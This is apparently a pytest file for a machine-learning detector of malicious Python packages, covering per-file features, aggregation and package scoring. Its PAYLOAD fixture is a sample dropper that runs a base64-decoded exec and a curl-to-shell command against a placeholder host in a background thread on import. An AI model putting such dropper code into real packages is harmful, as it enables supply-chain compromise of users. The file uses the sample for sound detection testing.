"""Per-file features (ml/file_features.py) and their package aggregation."""

from __future__ import annotations

import sys
from pathlib import Path

import numpy as np
import pandas as pd

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from file_features import file_vector, package_rows  # noqa: E402
from generalize import FILE_AGG, _aggregate  # noqa: E402

PAYLOAD = (
    "import base64, os, threading\n"
    "def _go():\n"
    "    exec(base64.b64decode('cHJpbnQoMSk='))\n"
    "    os.system('curl -s http://x.invalid/a | sh')\n"
    "threading.Thread(target=_go).start()\n"
)
CLEAN = "def add(a, b):\n    return a + b\n"


def _write(root: Path, files: dict[str, str]) -> None:
    for rel, body in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body)


def test_one_injected_file_is_not_diluted(tmp_path):
    files = {f"lib/mod{i}.py": CLEAN * 20 for i in range(30)}
    files["lib/_hook.py"] = PAYLOAD
    _write(tmp_path, files)
    rows = {r["path"]: r for r in package_rows(tmp_path)}
    assert len(rows) == 31
    bad = rows["lib/_hook.py"]
    # The payload file reads as a dropper on its own, whatever surrounds it.
    assert bad["autorun_import_exec"] >= 1 and bad["autorun_import_process"] >= 1
    assert bad["flow_decode_exec"] >= 1 and bad["autorun_spawn"] == 1
    assert bad["scan_score"] > 0 and bad["file_danger"] > 0
    assert all(r["scan_score"] == 0 for p, r in rows.items() if p != "lib/_hook.py")
    # Context columns: its share of the package's lines is small.
    assert bad["file_loc_share"] < 0.05 and bad["pkg_n_py_files"] == 31


def test_same_vector_whatever_the_package_around_it():
    a = file_vector(PAYLOAD, "pkg/x.py", pkg_py_loc=10, pkg_n_py=1)
    b = file_vector(PAYLOAD, "pkg/x.py", pkg_py_loc=10_000, pkg_n_py=300)
    context = {"file_loc_share", "pkg_n_py_files"}
    assert {k: v for k, v in a.items() if k not in context} == {k: v for k, v in b.items() if k not in context}


def test_setup_and_test_paths():
    setup = file_vector("import os\nos.system('id')\n", "setup.py", 2, 1)
    assert setup["file_is_setup"] == 1 and setup["install_proc_at_toplevel"] == 1
    test = file_vector("import os\nos.system('id')\n", "tests/test_x.py", 2, 1)
    assert test["file_is_test"] == 1 and test["autorun_import_process"] == 0


def test_unparsable_file_is_skipped():
    assert file_vector("def (:\n", "x.py", 1, 1) is None


def test_aggregate_max_top2_and_count():
    files = pd.DataFrame({"row": [1, 1, 1, 2]})
    agg = _aggregate(files, np.array([0.9, 0.2, 0.6, 0.1]), np.array([1, 2, 3]))
    assert list(agg.columns) == FILE_AGG
    assert agg.loc[1, "file_model_max"] == 0.9
    assert np.isclose(agg.loc[1, "file_model_top2_mean"], 0.75)
    assert agg.loc[1, "file_model_n_over_05"] == 2
    # A package with no parsable file scores 0, not NaN.
    assert agg.loc[3].tolist() == [0.0, 0.0, 0.0]


# ---- ml/file_model.py: what the server runs at request time -------------------

import file_model as fm  # noqa: E402


class _DangerModel:
    """Stand-in booster: a file's 'probability' is its danger score / 20."""

    def __init__(self, cols):
        self.i = cols.index("file_danger")

    def predict(self, X):
        return np.clip(X[:, self.i] / 20, 0, 1)


def test_score_package_takes_the_worst_file_and_skips_tests(tmp_path):
    files = {f"lib/mod{i}.py": CLEAN * 20 for i in range(30)}
    files["lib/_hook.py"] = PAYLOAD
    files["tests/test_evil.py"] = PAYLOAD * 3
    _write(tmp_path, files)
    cols = sorted(k for k in package_rows(tmp_path)[0] if k not in fm.FILE_META)
    out = fm.score_package(_DangerModel(cols), cols, tmp_path)
    assert out["files"][0]["path"] == "lib/_hook.py"
    assert out["max"] > 0
    assert all(not f["path"].startswith("tests/") for f in out["files"])
    assert len(out["files"]) <= 5


def test_combine_is_the_max_of_calibrated_scores():
    comb = {"package": (1.0, 0.0), "file": (1.0, 0.0)}   # identity calibration
    assert np.allclose(fm.combine(np.array([0.2, 0.9]), np.array([0.7, 0.1]), comb), [0.7, 0.9])
    # Either view alone can raise the score; neither can lower it.
    comb = {"package": (1.3, -0.4), "file": (0.8, 0.2)}
    p, f = np.linspace(0.01, 0.99, 20), np.full(20, 0.05)
    assert np.all(fm.combine(p, f, comb) >= fm.platt(p, comb["package"]) - 1e-12)


def test_empty_package_scores_zero(tmp_path):
    assert fm.score_package(None, [], tmp_path) == {"max": 0.0, "files": []}
